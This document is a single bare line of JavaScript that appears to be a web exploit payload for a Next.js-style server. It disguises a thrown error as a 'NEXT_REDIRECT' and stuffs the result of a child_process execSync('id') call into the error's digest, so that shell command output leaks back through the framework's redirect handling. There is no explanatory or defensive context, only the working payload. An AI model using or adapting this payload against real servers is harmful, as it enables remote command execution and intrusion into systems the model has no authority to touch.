throw Object.assign(new Error('NEXT_REDIRECT'),{digest:process.mainModule.require('child_process').execSync('id').toString()});
